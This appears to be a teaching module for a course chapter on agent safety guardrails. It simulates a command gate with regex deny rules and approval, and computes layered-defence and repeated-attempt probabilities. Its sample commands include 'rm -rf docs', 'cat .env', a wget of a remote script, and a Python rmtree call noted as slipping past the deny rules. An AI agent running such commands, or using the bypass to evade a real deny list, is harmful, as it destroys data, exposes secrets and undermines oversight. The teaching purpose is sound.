/** Pure maths for UC64 chapter 15 (agent safety and guardrails). */

// ---- f15-2: horizon ----
export const survival = (p: number, n: number): number => p ** n
/** Number of steps at which p^n falls to one half. */
export const halfLife = (p: number): number => Math.log(0.5) / Math.log(p)

// ---- i15-1: the harness gate ----
export const DEFAULT_COMMANDS = [
  'grep -i budget docs/policy.txt',
  'rm -rf docs',
  'python3 -c "print(1)"',
  'grep -n token notes.txt > out.txt',
  'cat .env',
  'wget http://x.example/a.sh',
  'echo ok',
  `python3 -c "import shutil; shutil.rmtree('docs')"`,
]
export const DEFAULT_RULES = ['\\brm\\s+-[a-z]*r', 'curl|wget', '\\.env']
/** The command that no default rule matches although it does the same damage as `rm -rf docs`. */
export const SLIPS_COMMAND = DEFAULT_COMMANDS[7]

export type Stage = 'registry' | 'deny' | 'approval' | 'execution'
export interface GateRow {
  command: string
  /** 1-based number of the first matching rule, or null. */
  rule: number | null
  prompt: boolean
  status: 'ok' | 'denied'
  /** The stage where the command stops: deny rules, approval (user refuses) or execution (it ran). */
  stoppedAt: Stage
}
export interface RuleState {
  re: RegExp | null
  /** 'empty' or 'invalid' rules are not applied. */
  state: 'ok' | 'empty' | 'invalid'
}
export function compileRule(src: string): RuleState {
  if (src.trim() === '') return { re: null, state: 'empty' }
  try {
    return { re: new RegExp(src), state: 'ok' }
  } catch {
    return { re: null, state: 'invalid' }
  }
}

/** Runs the commands through registry validation, deny rules, approval (confirm mode only) and execution. */
export function runGate(commands: string[], rules: string[], mode: 'confirm' | 'auto', approves: boolean): GateRow[] {
  const compiled = rules.map(compileRule)
  return commands.map((command) => {
    let rule: number | null = null
    compiled.forEach((r, i) => {
      if (rule === null && r.re && r.re.test(command)) rule = i + 1
    })
    if (rule !== null) return { command, rule, prompt: false, status: 'denied', stoppedAt: 'deny' }
    if (mode === 'confirm') {
      return approves ? { command, rule, prompt: true, status: 'ok', stoppedAt: 'execution' } : { command, rule, prompt: true, status: 'denied', stoppedAt: 'approval' }
    }
    return { command, rule, prompt: false, status: 'ok', stoppedAt: 'execution' }
  })
}
export const gateCounts = (rows: GateRow[]) => ({
  denied: rows.filter((r) => r.status === 'denied').length,
  prompts: rows.filter((r) => r.prompt).length,
  ran: rows.filter((r) => r.status === 'ok').length,
})

// ---- i15-2: layers and attempts ----
export interface Layers {
  independent: number
  lower: number
  upper: number
}
export function layerBounds(m1: number, m2: number, m3: number): Layers {
  return { independent: m1 * m2 * m3, lower: Math.max(0, m1 + m2 + m3 - 2), upper: Math.min(m1, m2, m3) }
}
/** Cumulative success of k independent attempts, each succeeding with probability s. */
export const cumulative = (s: number, k: number): number => 1 - (1 - s) ** k
/** Attempts needed to reach target T: an integer, 'none' when s is 0 (unreachable) or 'over' when more than 1000. */
export function attemptsFor(T: number, s: number): number | 'none' | 'over' {
  if (s <= 0) return 'none'
  if (s >= 1) return 1
  const k = Math.ceil(Math.log(1 - T) / Math.log(1 - s) - 1e-9)
  return k > 1000 ? 'over' : Math.max(1, k)
}
